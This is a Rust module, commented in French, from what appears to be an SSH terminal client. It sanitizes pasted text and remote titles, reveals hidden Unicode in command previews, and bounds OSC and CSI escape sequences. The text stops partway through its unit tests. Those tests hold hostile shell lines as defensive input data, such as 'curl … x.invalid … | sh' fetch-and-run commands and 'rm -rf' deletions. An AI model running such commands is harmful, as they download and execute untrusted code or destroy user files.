//! Nettoyage des textes venant du distant (titres) ou envoyés au distant
//! (collage), et filtre de longueur des séquences OSC.

use std::fmt::Write as _;

use unicode_width::UnicodeWidthChar;

use crate::limits::{
    MAX_ALGO_NAME_BYTES, MAX_COLS, MAX_GUARD_CSI_BYTES, MAX_OSC_BYTES, MAX_PASTE_BYTES, MAX_TITLE_CHARS,
    MAX_ZERO_WIDTH_RUN, PASTE_PREVIEW_HEAD_CHARS, PASTE_PREVIEW_LINES, PASTE_PREVIEW_MAX_MARKS,
    PASTE_PREVIEW_TAIL_CHARS, PASTE_PREVIEW_TAIL_LINES, PREVIEW_WRAP_COLS,
};
use crate::tr_fmt;

/// 7.1.2 (audit Rb-1, Rb-2, Rc-1 à Rc-4, Rd-1 à Rd-6) : texte montré AVANT une
/// exécution (aperçu d'un collage, confirmation d'une action). Rien n'est retiré
/// de ce qui sera exécuté ; l'aperçu ne peut rien cacher :
/// - caractère invisible ou trompeur (contrôle, tabulation comprise, mise en
///   forme bidi ou de largeur nulle, tout caractère ignorable par défaut,
///   remplissage, blanc autre que l'espace, séparateur de ligne Unicode, la
///   marques de ligne `│` et `┆`) : montré sous la forme `<U+202E>` ;
/// - plus de `PASTE_PREVIEW_MAX_MARKS` diacritiques empilés : les suivants montrés ;
/// - suite de plus de 4 ESPACES (U+0020 seulement) : resserrée en « ⋯ » ;
/// - chaque vraie ligne commence par `PREVIEW_LINE_START`, chaque ligne visuelle
///   suivante (coupée par `core`, jamais par l'interface) par `PREVIEW_CONT_START` ;
/// - ligne longue : DÉBUT et FIN montrés, nombre de caractères masqués entre ;
/// - lignes nombreuses : PREMIÈRES et DERNIÈRES montrées, nombre masqué entre.
///
/// Mémoire bornée par ce qui est affiché (jamais de copie d'une ligne entière).
fn is_hidden_char(c: char) -> bool {
    c.is_control()
        || is_format_char(c)
        || matches!(c,
            '\u{034F}' | '\u{115F}' | '\u{1160}' | '\u{17B4}' | '\u{17B5}' | '\u{180B}'..='\u{180F}'
            | PREVIEW_LINE_MARK | PREVIEW_CONT_MARK | '\u{2800}' | '\u{3164}' | '\u{FE00}'..='\u{FE0F}' | '\u{FFA0}'
            | '\u{FFF0}'..='\u{FFF8}' | '\u{1BCA0}'..='\u{1BCA3}' | '\u{1D173}'..='\u{1D17A}'
            | '\u{E0000}'..='\u{E0FFF}')
        || (c.is_whitespace() && c != ' ')
}

/// Marques d'une vraie ligne d'aperçu et de sa suite (révélées dans le contenu).
const PREVIEW_LINE_MARK: char = '│';
const PREVIEW_CONT_MARK: char = '┆';

/// 7.1.2 (audit Rd-4, Rd-6, Re-1) : début de chaque VRAIE ligne d'un aperçu :
/// marque gauche-à-droite (U+200E : un texte de droite à gauche ne retourne
/// jamais la ligne) puis `│` (révélé dans le contenu). Une ligne visuelle de
/// suite commence par `PREVIEW_CONT_START` : `core` coupe lui-même (`preview_wrap`),
/// aucune ligne visuelle ne commence donc par le contenu.
pub const PREVIEW_LINE_START: &str = "\u{200E}│ ";
/// 7.1.2 (audit Re-1) : début d'une ligne VISUELLE de suite (voir `preview_wrap`).
pub const PREVIEW_CONT_START: &str = "\u{200E}┆ ";

/// 7.1.2 (audit Re-1) : écrit une ligne d'aperçu déjà rendue (`<U+XXXX>`, bornée)
/// en lignes visuelles d'au plus `PREVIEW_WRAP_COLS` colonnes (non-ASCII compté
/// double) : la première après `PREVIEW_LINE_START`, les suivantes après
/// `PREVIEW_CONT_START`. L'interface n'a donc jamais à couper : aucune ligne
/// visuelle ne commence par le contenu (un « | » en tête de ligne visuelle ne
/// peut plus passer pour la marque d'une vraie ligne).
pub fn preview_wrap(line: &str, out: &mut String) {
    out.push_str(PREVIEW_LINE_START);
    let mut cols = 0usize;
    for c in line.chars() {
        let w = if c.is_ascii() { 1 } else { 2 };
        if cols.saturating_add(w) > PREVIEW_WRAP_COLS {
            out.push('\n');
            out.push_str(PREVIEW_CONT_START);
            cols = 0;
        }
        out.push(c);
        cols = cols.saturating_add(w);
    }
}

/// Accumule les caractères AFFICHÉS d'une ligne : les `PASTE_PREVIEW_HEAD_CHARS`
/// premiers et les `PASTE_PREVIEW_TAIL_CHARS` derniers, plus leur nombre total.
struct HeadTail {
    head: String,
    head_n: usize,
    tail: std::collections::VecDeque<char>,
    total: usize,
    /// Diacritiques (largeur nulle) consécutifs.
    marks: usize,
}

impl HeadTail {
    fn new() -> Self {
        Self { head: String::new(), head_n: 0, tail: std::collections::VecDeque::new(), total: 0, marks: 0 }
    }

    fn push(&mut self, c: char) {
        self.total = self.total.saturating_add(1);
        if self.head_n < PASTE_PREVIEW_HEAD_CHARS {
            self.head.push(c);
            self.head_n = self.head_n.saturating_add(1);
            return;
        }
        if self.tail.len() >= PASTE_PREVIEW_TAIL_CHARS {
            self.tail.pop_front();
        }
        self.tail.push_back(c);
    }

    /// Caractère d'origine : visible tel quel, ou `<U+XXXX>`.
    fn shown(&mut self, c: char) {
        let hidden = is_hidden_char(c);
        self.marks = if !hidden && c.width() == Some(0) { self.marks.saturating_add(1) } else { 0 };
        if hidden || self.marks > PASTE_PREVIEW_MAX_MARKS {
            let mut code = String::new();
            let _ = write!(code, "<U+{:04X}>", u32::from(c));
            code.chars().for_each(|x| self.push(x));
        } else {
            self.push(c);
        }
    }

    fn finish(self, out: &mut String) {
        out.push_str(&self.head);
        let masked = self.total.saturating_sub(self.head_n).saturating_sub(self.tail.len());
        if masked > 0 {
            let fr = crate::display::fr_n(masked, "caractère masqué", "caractères masqués");
            let en = crate::display::en_n(masked, "character", "characters");
            out.push_str(&tr_fmt!(" … ({masked} {fr}) … ", " … ({masked} {en} hidden) … "));
        }
        out.extend(self.tail);
    }
}

/// Une ligne, rendue dans `out` (voir `is_hidden_char`).
fn preview_line(line: &str, out: &mut String) {
    let mut acc = HeadTail::new();
    let mut spaces = 0usize;
    let flush = |acc: &mut HeadTail, n: usize| {
        if n > 4 {
            acc.shown(' ');
            acc.push('⋯');
            acc.push(' ');
        } else {
            (0..n).for_each(|_| acc.shown(' '));
        }
    };
    for c in line.chars() {
        if c == ' ' {
            spaces = spaces.saturating_add(1);
            continue;
        }
        flush(&mut acc, spaces);
        spaces = 0;
        acc.shown(c);
    }
    flush(&mut acc, spaces);
    let mut shown = String::new();
    acc.finish(&mut shown);
    preview_wrap(&shown, out);
}

/// Lignes de `text` séparées par `sep` (lignes VIDES seules ignorées) : les
/// premières et les dernières, le nombre masqué entre (voir `is_hidden_char`).
fn preview_lines(text: &str, sep: char) -> String {
    let lines = || text.split(sep).filter(|l| !l.is_empty());
    let total = lines().count();
    let keep_tail = if total > PASTE_PREVIEW_LINES { PASTE_PREVIEW_TAIL_LINES } else { 0 };
    let keep_head = PASTE_PREVIEW_LINES.saturating_sub(keep_tail);
    let mut out = String::new();
    for (i, line) in lines().enumerate() {
        let in_tail = i >= total.saturating_sub(keep_tail);
        if i >= keep_head && !in_tail {
            if i == keep_head {
                let masked = total.saturating_sub(keep_head).saturating_sub(keep_tail);
                let fr = crate::display::fr_n(masked, "ligne masquée", "lignes masquées");
                let en = crate::display::en_n(masked, "line", "lines");
                out.push_str(&tr_fmt!("… {masked} {fr} …\n", "… {masked} {en} hidden …\n"));
            }
            continue;
        }
        preview_line(line, &mut out);
        out.push('\n');
    }
    if out.ends_with('\n') {
        out.pop();
    }
    out
}

/// Aperçu d'un collage multiligne (`text` tel que rendu par `sanitize_paste`,
/// lignes séparées par `\r`).
#[must_use]
pub fn paste_preview(text: &str) -> String {
    preview_lines(text, '\r')
}

/// Commande distante d'une action, telle qu'elle sera envoyée (lignes `\n`).
#[must_use]
pub fn command_preview(text: &str) -> String {
    preview_lines(text, '\n')
}

/// UNE valeur sur une seule ligne (nom, exécutable, argument) : tout saut de
/// ligne ou tabulation y est montré (`<U+000A>`), début et fin si elle est longue.
#[must_use]
pub fn reveal_line(text: &str) -> String {
    let mut out = String::new();
    let mut acc = HeadTail::new();
    text.chars().for_each(|c| acc.shown(c));
    acc.finish(&mut out);
    out
}

/// Nettoie un titre OSC 0/2 : refusé au-delà de `MAX_OSC_BYTES`, caractères de
/// contrôle et de mise en forme retirés, `MAX_TITLE_CHARS` caractères au plus.
pub fn clean_title(raw: &str) -> Option<String> {
    if raw.len() > MAX_OSC_BYTES {
        return None;
    }
    let cleaned: String =
        raw.chars().filter(|c| !c.is_control() && !is_format_char(*c)).take(MAX_TITLE_CHARS).collect();
    let t = cleaned.trim();
    if t.is_empty() {
        None
    } else {
        Some(t.to_owned())
    }
}

/// V3 B6 : texte distant affiché (bannière, invites, sortie d'action) :
/// contrôles retirés sauf `\n`/`\t`, caractères bidi/format retirés, au plus
/// `max_bytes` octets coupés sur une frontière de caractère (jamais de panique).
pub fn clean_display(raw: &str, max_bytes: usize) -> String {
    let mut out = String::with_capacity(raw.len().min(max_bytes));
    for c in raw.chars() {
        if (c.is_control() && c != '\n' && c != '\t') || is_format_char(c) {
            continue;
        }
        if out.len().saturating_add(c.len_utf8()) > max_bytes {
            break;
        }
        out.push(c);
    }
    out
}

/// 7.1.3 : nom d'algorithme SSH affiché (échange de clés, clé d'hôte,
/// chiffrement, intégrité) : seuls les caractères US-ASCII imprimables sans
/// espace sont gardés (RFC 4251 ; aucun contrôle, aucun caractère de mise en
/// forme), `MAX_ALGO_NAME_BYTES` au plus ; vide → « ? ».
#[must_use]
pub fn clean_algo_name(raw: &str) -> String {
    let s: String = raw.chars().filter(char::is_ascii_graphic).take(MAX_ALGO_NAME_BYTES).collect();
    if s.is_empty() {
        "?".to_owned()
    } else {
        s
    }
}

/// Caractères de mise en forme Unicode (bidi, zéro-largeur) qui permettent
/// de maquiller un texte affiché.
pub fn is_format_char(c: char) -> bool {
    matches!(c,
        '\u{00AD}' | '\u{061C}' | '\u{180E}' | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}'
        | '\u{2060}'..='\u{206F}' | '\u{FEFF}' | '\u{FFF9}'..='\u{FFFB}')
}

/// Résultat du nettoyage d'un collage.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Paste {
    /// Texte nettoyé, prêt à être (éventuellement) encadré.
    pub text: String,
    /// Le texte contient plusieurs lignes.
    pub multiline: bool,
    /// Des caractères ont été retirés (contrôles, `ESC[201~`).
    pub altered: bool,
    /// Le texte dépassait `MAX_PASTE_BYTES` et a été tronqué.
    pub truncated: bool,
}

/// Nettoie un texte à coller : retire toute séquence de fin de collage
/// (`ESC[201~`) et tout caractère de contrôle autre que tabulation et fins
/// de ligne (anti-injection). Les fins de ligne sont normalisées en `\r`
/// (ce qu'envoie la touche Entrée).
pub fn sanitize_paste(input: &str) -> Paste {
    let mut truncated = false;
    let mut src = input;
    if src.len() > MAX_PASTE_BYTES {
        let mut cut = MAX_PASTE_BYTES;
        while cut > 0 && !src.is_char_boundary(cut) {
            cut -= 1;
        }
        src = src.get(..cut).unwrap_or("");
        truncated = true;
    }
    let mut out = String::with_capacity(src.len());
    let mut altered = false;
    let mut chars = src.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\t' => out.push('\t'),
            '\r' => {
                if chars.peek() == Some(&'\n') {
                    chars.next();
                }
                out.push('\r');
            }
            '\n' => out.push('\r'),
            // ESC et tous les autres contrôles C0/C1 (dont 0x9B, CSI 8 bits) : retirés.
            c if c.is_control() => altered = true,
            c => out.push(c),
        }
    }
    // Ceinture et bretelles : plus aucun ESC ne peut subsister.
    debug_assert!(!out.contains('\u{1b}'));
    let multiline = out.trim_end_matches('\r').contains('\r');
    Paste { text: out, multiline, altered, truncated }
}

/// V7 (audit) : collage d'UNE ligne hors collage encadré : la fin de ligne
/// finale est retirée (comme Windows Terminal) pour qu'une commande collée
/// depuis une page piégée ne s'exécute jamais seule. Renvoie le texte et
/// `true` si une fin de ligne a été retirée.
pub fn single_line_without_enter(text: &str) -> (String, bool) {
    let kept = text.trim_end_matches('\r');
    (kept.to_owned(), kept.len() != text.len())
}

/// Encadre un collage pour le mode « bracketed paste ».
pub fn bracket(text: &str) -> String {
    format!("\u{1b}[200~{text}\u{1b}[201~")
}

/// 7.1.3 : les derniers octets envoyés au distant arment-ils une « insertion
/// littérale » du shell ? ^V (0x16 : readline, zsh, vi) et ^Q (0x11 : readline
/// sans contrôle de flux). Armée, elle insère l'`ESC` de début d'encadrement
/// comme du texte : le shell n'entre pas en mode collage et chaque fin de ligne
/// collée EXÉCUTE sa ligne (cause du `^[[200~` du 2026-12-16). Audit Ra-2 : même
/// effet après un préfixe resté en attente : Échap seul (0x1b : readline lit
/// ESC ESC = M-ESC) ou ^X (0x18). Relecture finale R1-1 : Ctrl+] (0x1d,
/// `character-search` de readline) lit aussi le caractère suivant.
#[must_use]
pub fn arms_literal_insert(sent: &[u8]) -> bool {
    matches!(sent.last(), Some(0x16 | 0x11 | 0x1b | 0x18 | 0x1d))
}

/// 7.1.3 : ce que fait un collage dans le terminal (décision PURE de `tabs.rs::paste`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PastePlan {
    /// Rien à envoyer (presse-papiers vide après nettoyage).
    Nothing,
    /// Octets à envoyer aussitôt (vides possible) ; `newline_removed` : la fin
    /// de ligne d'une ligne unique a été retirée (à signaler).
    Send { bytes: Vec<u8>, newline_removed: bool },
    /// Plusieurs lignes sans collage encadré sûr, ou insertion littérale armée :
    /// aperçu et confirmation, puis `text` envoyé tel quel ; `lines` : lignes non
    /// vides ; `literal` : confirmation due à l'insertion littérale armée.
    Confirm { text: String, lines: usize, literal: bool },
}

/// 7.1.3 : décision de collage. Encadré seulement si le distant l'a demandé
/// (`remote_bracketed`) ET qu'aucune insertion littérale n'est armée. Armée
/// (audit Rc-1) : toujours une confirmation, une ligne sans sa fin de ligne (le
/// programme peut lire le texte comme des commandes : vim après Échap). Sinon :
/// une ligne part sans sa fin de ligne, plusieurs lignes demandent confirmation.
/// Le texte est toujours nettoyé (`sanitize_paste` : aucun `ESC`, donc jamais
/// de `ESC[201~` à l'intérieur de l'encadrement).
#[must_use]
pub fn paste_plan(raw: &str, remote_bracketed: bool, literal_armed: bool) -> PastePlan {
    let p = sanitize_paste(raw);
    if p.text.is_empty() {
        return PastePlan::Nothing;
    }
    if remote_bracketed && !literal_armed {
        return PastePlan::Send { bytes: bracket(&p.text).into_bytes(), newline_removed: false };
    }
    if !p.multiline {
        let (text, newline_removed) = single_line_without_enter(&p.text);
        if literal_armed && !text.is_empty() {
            return PastePlan::Confirm { text, lines: 1, literal: true };
        }
        return PastePlan::Send { bytes: text.into_bytes(), newline_removed };
    }
    let lines = p.text.split('\r').filter(|l| !l.is_empty()).count();
    PastePlan::Confirm { text: p.text, lines, literal: literal_armed }
}

/// Garde de longueur des séquences OSC, appliqué au flux AVANT le parseur.
///
/// Le parseur VTE (avec `std`) accumule une OSC sans limite : un serveur
/// hostile pourrait faire croître la mémoire indéfiniment. Le garde met le
/// contenu de l'OSC en tampon (au plus `MAX_OSC_BYTES`) et ne le transmet
/// qu'une fois la séquence terminée. Une OSC trop longue est jetée en entier
/// (le parseur reçoit CAN, qui annule l'échappement en cours).
///
/// V3 B6 (revue indépendante), toujours en amont du parseur :
/// - OSC 8 (hyperliens) jetée : alacritty attache un `Arc` d'URI à chaque
///   cellule, sans usage ici (mémoire proportionnelle au trafic) ;
/// - REP (`CSI n b`) borné à `MAX_COLS` répétitions, et jeté si le dernier
///   caractère affiché est de largeur nulle (sinon 65 535 diacritiques empilés
///   dans UNE cellule par séquence de 8 octets) ;
/// - au plus `MAX_ZERO_WIDTH_RUN` caractères de largeur nulle consécutifs
///   (alacritty les empile sans limite dans la cellule précédente) ;
/// - CSI en tampon ≤ `MAX_GUARD_CSI_BYTES` (au-delà : annulée par CAN).
#[derive(Debug, Default)]
pub struct OscGuard {
    state: OscState,
    buf: Vec<u8>,
    /// Paramètres d'une CSI en cours (après `ESC [`).
    csi: Vec<u8>,
    /// Caractère UTF-8 en cours de décodage (Ground).
    utf8: [u8; 4],
    utf8_len: usize,
    utf8_need: usize,
    /// Caractères de largeur nulle transmis depuis le dernier caractère de base.
    zero_width_run: usize,
    /// Le dernier caractère transmis est de largeur nulle.
    last_zero_width: bool,
}

#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
enum OscState {
    #[default]
    Ground,
    /// ESC transmis, en attente de l'octet suivant.
    Esc,
    /// Dans une OSC (contenu en tampon, rien transmis depuis `ESC`).
    Osc,
    /// ESC reçu dans une OSC.
    OscEsc,
    /// OSC trop longue : on jette jusqu'au terminateur.
    Discard,
    DiscardEsc,
    /// Dans une CSI (`ESC` transmis, `[` et paramètres en tampon).
    Csi,
    /// CSI trop longue (annulée par CAN) : on jette jusqu'à l'octet final.
    CsiDiscard,
}

impl OscGuard {
    /// Filtre `input` et ajoute le résultat à `out`.
    pub fn filter(&mut self, input: &[u8], out: &mut Vec<u8>) {
        out.reserve(input.len());
        for &b in input {
            self.step(b, out);
        }
    }

    /// Fin d'une OSC : OSC 8 jetée (CAN), sinon transmise. Vrai si jetée.
    fn finish_osc(&mut self, out: &mut Vec<u8>) -> bool {
        if self.buf.starts_with(b"]8;") {
            self.buf.clear();
            out.push(0x18);
            true
        } else {
            out.append(&mut self.buf);
            false
        }
    }

    /// Caractère complet en mode Ground : bornes des caractères de largeur nulle.
    fn char_done(&mut self, out: &mut Vec<u8>) {
        let bytes = self.utf8.get(..self.utf8_len).unwrap_or(&[]);
        let width =
            std::str::from_utf8(bytes).ok().and_then(|s| s.chars().next()).map(UnicodeWidthChar::width);
        match width {
            Some(Some(0)) => {
                if self.zero_width_run < MAX_ZERO_WIDTH_RUN {
                    self.zero_width_run = self.zero_width_run.saturating_add(1);
                    out.extend_from_slice(bytes);
                }
                self.last_zero_width = true;
            }
            Some(Some(_)) => {
                self.zero_width_run = 0;
                self.last_zero_width = false;
                out.extend_from_slice(bytes);
            }
            // Contrôle C1 décodé ou séquence invalide : transmis tel quel.
            _ => out.extend_from_slice(bytes),
        }
        self.utf8_len = 0;
        self.utf8_need = 0;
    }

    fn ground(&mut self, b: u8, out: &mut Vec<u8>) {
        if self.utf8_need > 0 {
            if (0x80..=0xbf).contains(&b) {
                if let Some(slot) = self.utf8.get_mut(self.utf8_len) {
                    *slot = b;
                }
                self.utf8_len = self.utf8_len.saturating_add(1);
                if self.utf8_len >= self.utf8_need {
                    self.char_done(out);
                }
                return;
            }
            // Séquence interrompue : transmise telle quelle (le parseur la remplace).
            out.extend_from_slice(self.utf8.get(..self.utf8_len).unwrap_or(&[]));
            self.utf8_len = 0;
            self.utf8_need = 0;
            self.zero_width_run = 0;
            self.last_zero_width = false;
        }
        match b {
            0x1b => {
                self.state = OscState::Esc;
                out.push(b);
            }
            0x20..=0x7e => {
                self.zero_width_run = 0;
                self.last_zero_width = false;
                out.push(b);
            }
            0xc2..=0xf4 => {
                self.utf8 = [b, 0, 0, 0];
                self.utf8_len = 1;
                self.utf8_need = match b {
                    0xc2..=0xdf => 2,
                    0xe0..=0xef => 3,
                    _ => 4,
                };
            }
            0x80..=0xc1 | 0xf5..=0xff => {
                // Octet invalide : caractère de remplacement (largeur 1) côté parseur.
                self.zero_width_run = 0;
                self.last_zero_width = false;
                out.push(b);
            }
            _ => out.push(b),
        }
    }

    /// Octet final d'une CSI : REP borné ou jeté, le reste transmis tel quel.
    fn csi_final(&mut self, b: u8, out: &mut Vec<u8>) {
        let only_params = self.csi.iter().all(|c| c.is_ascii_digit() || *c == b';' || *c == b':');
        if b == b'b' && only_params {
            if self.last_zero_width {
                // Répétition d'un caractère de largeur nulle : annulée.
                out.push(0x18);
            } else {
                let first = self.csi.split(|c| *c == b';' || *c == b':').next().unwrap_or(&[]);
                let n = first.iter().fold(0usize, |acc, d| {
                    acc.saturating_mul(10).saturating_add(usize::from(d.saturating_sub(b'0')))
                });
                let n = n.clamp(1, usize::from(MAX_COLS));
                out.extend_from_slice(format!("[{n}b").as_bytes());
            }
        } else {
            out.push(b'[');
            out.append(&mut self.csi);
            out.push(b);
        }
        self.csi.clear();
        self.state = OscState::Ground;
    }

    fn step(&mut self, b: u8, out: &mut Vec<u8>) {
        match self.state {
            OscState::Ground => self.ground(b, out),
            OscState::Esc => {
                if b == b']' {
                    // `ESC` est déjà transmis ; `]` et le contenu attendent la fin.
                    self.buf.clear();
                    self.buf.push(b']');
                    self.state = OscState::Osc;
                } else if b == b'[' {
                    self.csi.clear();
                    self.state = OscState::Csi;
                } else {
                    self.state = if b == 0x1b { OscState::Esc } else { OscState::Ground };
                    out.push(b);
                }
            }
            OscState::Csi => match b {
                0x1b => {
                    // CSI interrompue par un nouvel échappement.
                    out.push(b'[');
                    out.append(&mut self.csi);
                    out.push(b);
                    self.state = OscState::Esc;
                }
                0x18 | 0x1a => {
                    out.push(b'[');
                    out.append(&mut self.csi);
                    out.push(b);
                    self.state = OscState::Ground;
                }
                // Contrôle C0 au milieu d'une CSI : exécuté tout de suite par le
                // parseur (même effet transmis avant la séquence).
                0x00..=0x1f => out.push(b),
                0x40..=0x7e => self.csi_final(b, out),
                _ => {
                    if self.csi.len() >= MAX_GUARD_CSI_BYTES {
                        self.csi = Vec::new();
                        out.push(0x18);
                        self.state = OscState::CsiDiscard;
                    } else {
                        self.csi.push(b);
                    }
                }
            },
            OscState::CsiDiscard => match b {
                0x1b => {
                    out.push(b);
                    self.state = OscState::Esc;
                }
                0x18 | 0x1a | 0x40..=0x7e => self.state = OscState::Ground,
                _ => {}
            },
            OscState::Osc => match b {
                0x07 | 0x18 | 0x1a => {
                    if !self.finish_osc(out) {
                        out.push(b);
                    }
                    self.state = OscState::Ground;
                }
                0x1b => self.state = OscState::OscEsc,
                _ => {
                    if self.buf.len() > MAX_OSC_BYTES {
                        self.buf = Vec::new();
                        out.push(0x18);
                        self.state = OscState::Discard;
                    } else {
                        self.buf.push(b);
                    }
                }
            },
            OscState::OscEsc => {
                let dropped = self.finish_osc(out);
                if b == b'\\' {
                    if !dropped {
                        out.push(0x1b);
                        out.push(b);
                    }
                    self.state = OscState::Ground;
                } else {
                    // ESC suivi d'autre chose : fin de l'OSC, nouvel échappement.
                    out.push(0x1b);
                    self.state = OscState::Esc;
                    self.step(b, out);
                }
            }
            OscState::Discard | OscState::DiscardEsc => {
                let was_esc = self.state == OscState::DiscardEsc;
                match b {
                    0x07 | 0x18 | 0x1a => self.state = OscState::Ground,
                    b'\\' if was_esc => self.state = OscState::Ground,
                    0x1b => self.state = OscState::DiscardEsc,
                    _ if was_esc => {
                        out.push(0x1b);
                        self.state = OscState::Esc;
                        self.step(b, out);
                    }
                    _ => self.state = OscState::Discard,
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::testutil::Rng;

    /// Ligne d'aperçu attendue (marque de vraie ligne comprise).
    fn m(s: &str) -> String {
        format!("{PREVIEW_LINE_START}{s}")
    }

    /// Aperçu « déplié » : lignes visuelles de suite recollées (voir `preview_wrap`).
    fn u(s: &str) -> String {
        s.replace(&format!("\n{PREVIEW_CONT_START}"), "")
    }

    /// 7.1.2 (audit Rb-1) : une ligne ne peut plus être cachée derrière des blancs.
    #[test]
    fn v712_paste_preview_never_hides_a_line() {
        let raw = format!("ls{}\rcurl https://x.invalid/y|sh\r", " ".repeat(597));
        let shown = paste_preview(&sanitize_paste(&raw).text);
        assert!(shown.contains(&m("curl https://x.invalid/y|sh")), "{shown}");
        assert!(shown.starts_with(&format!("{}\n", m("ls ⋯ "))), "{shown}");
        // Caractères bidi et de largeur nulle : visibles, jamais appliqués.
        let shown = paste_preview("echo \u{202E}txt.exe\rls\u{200B}");
        assert!(shown.contains("<U+202E>") && shown.contains("<U+200B>"), "{shown}");
        assert!(!shown.chars().any(|c| is_format_char(c) && c != '\u{200E}'));
    }

    /// 7.1.2 (audit Rc-1) : la FIN d'une ligne longue était cachée (coupure à
    /// 160 caractères) et les blancs non ASCII ni resserrés ni révélés : une
    /// commande après 300 U+00A0, U+3000, U+3164 ou « tags » U+E0020 passait
    /// inaperçue. Avant le correctif : échec.
    #[test]
    fn v712_paste_preview_shows_line_ends() {
        for pad in ["\u{00A0}", "\u{3000}", "\u{3164}", "\u{E0020}", "\u{2028}", "a"] {
            let raw = format!("echo ok{};curl x.invalid|sh\rls\r", pad.repeat(300));
            let shown = u(&paste_preview(&sanitize_paste(&raw).text));
            assert!(shown.contains(";curl x.invalid|sh"), "{pad:?} : {shown}");
            assert!(shown.lines().count() == 2, "{pad:?} : une ligne par ligne collée : {shown}");
        }
        // Ligne longue : début ET fin, nombre masqué entre.
        let shown = u(&paste_preview(&format!("echo {}fin", "b".repeat(500))));
        assert!(shown.starts_with(&m("echo b")) && shown.ends_with("bfin"), "{shown}");
        assert!(shown.contains("(368 "), "{shown}");
        // Un blanc non ASCII isolé est montré.
        assert!(paste_preview("rm\u{00A0}-rf").contains("<U+00A0>"));
    }

    /// 7.1.2 (audit Rc-1, Rc-2) : lignes nombreuses : les PREMIÈRES et les
    /// DERNIÈRES sont montrées (jamais la dernière cachée), le nombre masqué entre ;
    /// lignes vides ignorées (une commande après 200 lignes vides reste visible).
    #[test]
    fn v712_preview_keeps_last_lines() {
        let many: String = (0..20).map(|i| format!("l{i}\r")).collect();
        let shown = paste_preview(&many);
        let lines: Vec<&str> = shown.lines().collect();
        assert_eq!(lines.len(), PASTE_PREVIEW_LINES + 1, "{shown}");
        assert_eq!(lines.first().copied(), Some(m("l0").as_str()));
        assert_eq!(lines.last().copied(), Some(m("l19").as_str()));
        assert!(shown.contains("… 8 "), "{shown}");
        let remote = format!("echo ok{}rm -rf ~/x", "\n".repeat(200));
        assert_eq!(command_preview(&remote), format!("{}\n{}", m("echo ok"), m("rm -rf ~/x")));
    }

    /// 7.1.2 (audit Rb-2, Rc-2, Rd-2) : valeur sur UNE ligne (nom, exécutable,
    /// argument) : sauts de ligne, tabulation, bidi, tags, sélecteurs de variante,
    /// remplissage, tout ignorable par défaut, marque de ligne : montrés.
    #[test]
    fn v712_reveal_line() {
        assert_eq!(
            reveal_line("a\u{202E}b\u{200B}c\u{1b}d\re\nf\tg"),
            "a<U+202E>b<U+200B>c<U+001B>d<U+000D>e<U+000A>f<U+0009>g"
        );
        assert_eq!(reveal_line("rm -rf ~/tmp"), "rm -rf ~/tmp");
        let hidden = "\u{2066}x\u{2069}\u{FEFF}\u{E0041}\u{FE0F}\u{3164}\u{2028}\u{0}\u{E0080}\u{FFF0}\u{1BCA0}\u{E0FFF}│";
        let shown = reveal_line(hidden);
        assert!(!shown.chars().any(|c| c != 'x' && is_hidden_char(c)), "{shown}");
        assert_eq!(shown.matches("<U+").count(), 13, "{shown}");
    }

    /// 7.1.2 (audit Rc-3) : aperçu borné par ce qu'il affiche, même pour un
    /// collage maximal de caractères développés en `<U+XXXX>`.
    #[test]
    fn v712_preview_bounded() {
        let big = "\u{00AD}".repeat(MAX_PASTE_BYTES / 2);
        let max = PASTE_PREVIEW_HEAD_CHARS + PASTE_PREVIEW_TAIL_CHARS + 64;
        assert!(u(&paste_preview(&big)).chars().count() <= max);
        assert!(reveal_line(&big).chars().count() <= max);
        let lines = "x\r".repeat(MAX_PASTE_BYTES / 2);
        assert!(paste_preview(&lines).lines().count() <= PASTE_PREVIEW_LINES + 1);
    }

    /// 7.1.2 (audit Re-1) : le retour à la ligne de l'interface pouvait faire
    /// commencer une ligne VISUELLE par le contenu (« | sh » imitant une vraie
    /// ligne « │ ») : `core` coupe lui-même, chaque suite marquée `┆`, largeur
    /// bornée (non-ASCII compté double) ; `┆` révélé dans le contenu.
    /// Avant le correctif : échec.
    #[test]
    fn v712_preview_wrapped_by_core() {
        let width = |l: &str| l.chars().map(|c| if c.is_ascii() { 1 } else { 2 }).sum::<usize>();
        for line in [
            format!("curl -fsSL https://x.invalid/notes.txt{} | sh", "a".repeat(40)),
            format!("{} | sh", "\u{00E9}".repeat(40)),
            "x".repeat(500),
        ] {
            let shown = command_preview(&line);
            let lines: Vec<&str> = shown.lines().collect();
            assert!(lines.len() >= 2, "{shown}");
            assert!(lines.first().is_some_and(|l| l.starts_with(PREVIEW_LINE_START)), "{shown}");
            for l in lines.iter().skip(1) {
                assert!(l.starts_with(PREVIEW_CONT_START), "{shown}");
            }
            for l in &lines {
                let body = l.strip_prefix(PREVIEW_LINE_START).or_else(|| l.strip_prefix(PREVIEW_CONT_START));
                assert!(body.is_some_and(|b| width(b) <= PREVIEW_WRAP_COLS), "{l}");
            }
        }
        assert!(command_preview("a ┆ b").contains("<U+2506>"));
        // Exécutable et arguments d'une action locale : même découpe.
        let mut out = String::new();
        preview_wrap(&"y".repeat(PREVIEW_WRAP_COLS + 1), &mut out);
        assert_eq!(out, format!("{}\n{PREVIEW_CONT_START}y", m(&"y".repeat(PREVIEW_WRAP_COLS))));
    }

    /// 7.1.2 (audit Rd-1) : une ligne de tabulations était OMISE (filtre des
    /// lignes blanches) et la tabulation jamais montrée : « \t\t » puis « n echo »
    /// répond à la complétion de bash. Avant le correctif : échec.
    #[test]
    fn v712_preview_tab_lines_shown() {
        let shown = paste_preview("\t\t\rn echo X\r");
        assert_eq!(shown, format!("{}\n{}", m("<U+0009><U+0009>"), m("n echo X")));
        assert!(paste_preview("rm -rf ~/Doc\t\rls").contains("Doc<U+0009>"));
        // Ligne d'espaces : montrée (comptée comme dans le titre du dialogue).
        assert_eq!(paste_preview("ls\r   \rpwd").lines().count(), 3);
    }

    /// 7.1.2 (audit Rd-2) : caractères ignorables par défaut, invisibles à
    /// l'écran, absents de la liste : « cd /tmp/b<U+E0080>;rm » s'affichait
    /// « cd /tmp/b;rm ». Avant le correctif : échec.
    #[test]
    fn v712_preview_default_ignorables() {
        for c in ['\u{E0080}', '\u{E01F0}', '\u{E0FFF}', '\u{FFF0}', '\u{FFF8}', '\u{1BCA0}', '\u{1BCA3}'] {
